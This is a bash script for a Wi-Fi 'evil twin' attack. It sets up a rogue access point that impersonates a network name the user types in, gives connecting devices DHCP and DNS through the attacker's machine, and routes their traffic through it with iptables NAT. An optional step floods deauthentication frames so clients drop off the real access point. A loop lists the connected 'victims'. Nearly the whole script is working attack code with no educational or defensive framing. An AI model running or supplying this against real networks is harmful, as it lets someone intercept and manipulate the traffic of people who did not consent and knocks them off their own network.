#!/bin/bash
# Evil Twin Script - SWAPPED INTERFACES VERSION
# wlan1 = Rogue AP (monitor mode)
# wlan0 = Internet connection (managed mode)

set -e

if [[ $EUID -ne 0 ]]; then
    echo "This script must be run as root"
    exit 1
fi

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# SWAPPED INTERFACES
AP_IFACE="wlan1"          # Realtek - Will become rogue AP (monitor mode)
INET_IFACE="wlan0"        # Intel - Will stay connected to Internet (managed mode)
VIRT_IFACE="at0"
ROUTER_IP="192.168.66.1"
DHCP_RANGE="192.168.66.10,192.168.66.250"

# Trap for cleanup
cleanup() {
    echo -e "\n${YELLOW}[*] Cleaning up...${NC}"
    
    # Kill all processes
    pkill -f airbase-ng 2>/dev/null || true
    pkill -f dnsmasq 2>/dev/null || true
    pkill -f aireplay-ng 2>/dev/null || true
    
    # Stop monitor mode on wlan1
    airmon-ng stop "${AP_IFACE}mon" 2>/dev/null || true
    airmon-ng stop "$AP_IFACE" 2>/dev/null || true
    
    # Remove virtual interface
    ifconfig "$VIRT_IFACE" down 2>/dev/null || true
    
    # Clear iptables
    iptables -t nat -F 2>/dev/null || true
    iptables -F 2>/dev/null || true
    
    # Restart NetworkManager for wlan1 only
    nmcli device connect "$AP_IFACE" 2>/dev/null || true
    
    # Restart wlan0 Internet connection
    reconnect_internet
    
    # Remove temp files
    rm -f /tmp/evil-dhcp.conf 2>/dev/null || true
    
    echo -e "${GREEN}[*] Cleanup complete!${NC}"
    exit 0
}

trap cleanup INT TERM EXIT

# Function to reconnect wlan0 Internet
reconnect_internet() {
    echo -e "${YELLOW}[*] Reconnecting $INET_IFACE to Internet...${NC}"
    
    # Bring interface up
    ifconfig "$INET_IFACE" up 2>/dev/null || true
    
    # Try dhclient
    timeout 5 dhclient "$INET_IFACE" 2>/dev/null || true
    
    # Try NetworkManager if available
    if command -v nmcli &> /dev/null; then
        nmcli dev connect "$INET_IFACE" 2>/dev/null || true
    fi
    
    sleep 2
    
    # Check if we have Internet
    if ifconfig "$INET_IFACE" | grep -q "inet "; then
        echo -e "${GREEN}[+] $INET_IFACE has IP address${NC}"
        if ping -c 1 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; then
            echo -e "${GREEN}[+] Internet connection is active${NC}"
        fi
    else
        echo -e "${RED}[!] $INET_IFACE has no IP. You may need to reconnect manually.${NC}"
        echo -e "${YELLOW}Run: sudo nmcli dev wifi connect 'Private-Wifi'${NC}"
    fi
}

echo -e "${GREEN}"
echo "╔═══════════════════════════════════════╗"
echo "║     EVIL TWIN - SWAPPED INTERFACES    ║"
echo "║     wlan1 = Rogue AP                  ║"
echo "║     wlan0 = Internet                  ║"
echo "╚═══════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Current interface status:${NC}"
echo "  wlan0 (Intel): Internet connection"
echo "  wlan1 (Realtek): Will become rogue AP"
echo ""

# First, ensure wlan0 has stable Internet
echo -e "${YELLOW}[1] Ensuring $INET_IFACE has Internet connection...${NC}"
reconnect_internet

# Get target info
read -p "Target ESSID to impersonate: " TARGET_ESSID
read -p "Channel (1-14): " CHANNEL

# Kill interfering processes on wlan1 ONLY
echo -e "${YELLOW}[2] Preparing $AP_IFACE for monitor mode...${NC}"

# Disconnect wlan1 from NetworkManager
nmcli device disconnect "$AP_IFACE" 2>/dev/null || true

# Kill processes using wlan1
for pid in $(lsof -t /sys/class/net/$AP_IFACE 2>/dev/null); do
    pname=$(ps -p $pid -o comm= 2>/dev/null)
    echo "  Killing $pname (PID: $pid)"
    kill -9 $pid 2>/dev/null || true
done

# Put wlan1 down and into monitor mode
echo -e "${YELLOW}[3] Putting $AP_IFACE into monitor mode...${NC}"
ifconfig "$AP_IFACE" down 2>/dev/null || true

# Try airmon-ng
if airmon-ng start "$AP_IFACE" >/dev/null 2>&1; then
    sleep 2
    if iwconfig 2>/dev/null | grep -q "${AP_IFACE}mon"; then
        MON_IFACE="${AP_IFACE}mon"
        echo -e "${GREEN}[+] Monitor interface: $MON_IFACE${NC}"
    elif iwconfig 2>/dev/null | grep -q "mon0"; then
        MON_IFACE="mon0"
        echo -e "${GREEN}[+] Monitor interface: $MON_IFACE${NC}"
    else
        # Try manual method
        iwconfig "$AP_IFACE" mode monitor 2>/dev/null
        ifconfig "$AP_IFACE" up 2>/dev/null
        MON_IFACE="$AP_IFACE"
        echo -e "${GREEN}[+] Monitor interface: $MON_IFACE (manual)${NC}"
    fi
else
    echo -e "${RED}[!] airmon-ng failed. Trying manual method...${NC}"
    iwconfig "$AP_IFACE" mode monitor 2>/dev/null
    ifconfig "$AP_IFACE" up 2>/dev/null
    MON_IFACE="$AP_IFACE"
fi

# Check if monitor mode is active
if ! iwconfig "$MON_IFACE" 2>/dev/null | grep -q "Mode:Monitor"; then
    echo -e "${RED}[!] Failed to set monitor mode on $MON_IFACE${NC}"
    echo -e "${YELLOW}[*] Checking available modes...${NC}"
    iw list | grep -A 10 "Supported interface modes"
    exit 1
fi

# Start rogue AP
echo -e "${YELLOW}[4] Starting rogue AP: '$TARGET_ESSID' on channel $CHANNEL...${NC}"
airbase-ng -e "$TARGET_ESSID" -c "$CHANNEL" "$MON_IFACE" &
AP_PID=$!

# Wait for at0
echo -e "${YELLOW}[*] Waiting for virtual interface...${NC}"
for i in {1..10}; do
    if ifconfig | grep -q "$VIRT_IFACE"; then
        echo -e "${GREEN}[+] $VIRT_IFACE interface created${NC}"
        break
    fi
    sleep 1
done

# Configure at0
echo -e "${YELLOW}[5] Configuring network...${NC}"
ifconfig "$VIRT_IFACE" "$ROUTER_IP" netmask 255.255.255.0 up

# Start DHCP server
echo -e "${YELLOW}[6] Starting DHCP server...${NC}"
cat > /tmp/evil-dhcp.conf << EOF
interface=$VIRT_IFACE
dhcp-range=$DHCP_RANGE,12h
dhcp-option=3,$ROUTER_IP
dhcp-option=6,$ROUTER_IP
dhcp-authoritative
log-dhcp
EOF

dnsmasq -C /tmp/evil-dhcp.conf -d &
DNS_PID=$!
sleep 2

# Setup NAT and forwarding
echo -e "${YELLOW}[7] Setting up NAT and IP forwarding...${NC}"
echo 1 > /proc/sys/net/ipv4/ip_forward

# Clear existing rules
iptables -t nat -F
iptables -F

# Add NAT rules
iptables -t nat -A POSTROUTING -o "$INET_IFACE" -j MASQUERADE
iptables -A FORWARD -i "$VIRT_IFACE" -o "$INET_IFACE" -j ACCEPT
iptables -A FORWARD -i "$INET_IFACE" -o "$VIRT_IFACE" -m state --state RELATED,ESTABLISHED -j ACCEPT

# Optional deauth
echo ""
read -p "Do you want to deauth clients from real AP? (y/n): " DEAUTH_CHOICE
if [[ $DEAUTH_CHOICE == "y" || $DEAUTH_CHOICE == "Y" ]]; then
    read -p "Enter real AP BSSID (MAC address): " REAL_BSSID
    echo -e "${YELLOW}[*] Starting deauth attack...${NC}"
    aireplay-ng -0 0 -a "$REAL_BSSID" "$MON_IFACE" &
    DEAUTH_PID=$!
fi

# Display status
echo -e "\n${GREEN}════════════════════════════════════════${NC}"
echo -e "${GREEN}[+] EVIL TWIN IS RUNNING!${NC}"
echo -e "${GREEN}════════════════════════════════════════${NC}"
echo -e "Interface Configuration:"
echo -e "  ${YELLOW}wlan1 (Realtek)${NC} → Rogue AP (monitor mode)"
echo -e "  ${YELLOW}wlan0 (Intel)${NC} → Internet connection"
echo -e "  ${YELLOW}at0${NC} → Virtual interface for victims"
echo ""
echo -e "Network Details:"
echo -e "  Target ESSID: ${YELLOW}$TARGET_ESSID${NC}"
echo -e "  Gateway IP: ${YELLOW}$ROUTER_IP${NC}"
echo -e "  DHCP Range: ${YELLOW}$DHCP_RANGE${NC}"
echo -e "  Monitor Interface: ${YELLOW}$MON_IFACE${NC}"
echo ""

# Check Internet status
echo -e "${YELLOW}[*] Checking Internet connectivity...${NC}"
if ping -c 2 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; then
    echo -e "${GREEN}[+] Internet connection is active on $INET_IFACE${NC}"
else
    echo -e "${RED}[!] No Internet on $INET_IFACE. Trying to reconnect...${NC}"
    reconnect_internet
fi

# Show connected clients
show_clients() {
    if [[ -f /var/lib/misc/dnsmasq.leases ]]; then
        CLIENT_COUNT=$(wc -l < /var/lib/misc/dnsmasq.leases 2>/dev/null || echo "0")
        if [[ $CLIENT_COUNT -gt 0 ]]; then
            echo -e "\n${GREEN}[+] $CLIENT_COUNT victim(s) connected:${NC}"
            cat /var/lib/misc/dnsmasq.leases
        else
            echo -e "\n${YELLOW}[*] Waiting for victims to connect...${NC}"
        fi
    fi
}

echo ""
echo -e "${RED}Press Ctrl+C to stop everything${NC}"
echo ""

# Main loop
COUNTER=0
while true; do
    # Show clients every 10 seconds
    if [[ $((COUNTER % 10)) -eq 0 ]]; then
        show_clients
    fi
    
    # Check Internet every 30 seconds
    if [[ $((COUNTER % 30)) -eq 0 ]]; then
        if ! ping -c 1 -I "$INET_IFACE" 8.8.8.8 &>/dev/null; then
            echo -e "${YELLOW}[!] Internet connection lost. Reconnecting...${NC}"
            reconnect_internet
        fi
    fi
    
    sleep 1
    COUNTER=$((COUNTER + 1))
done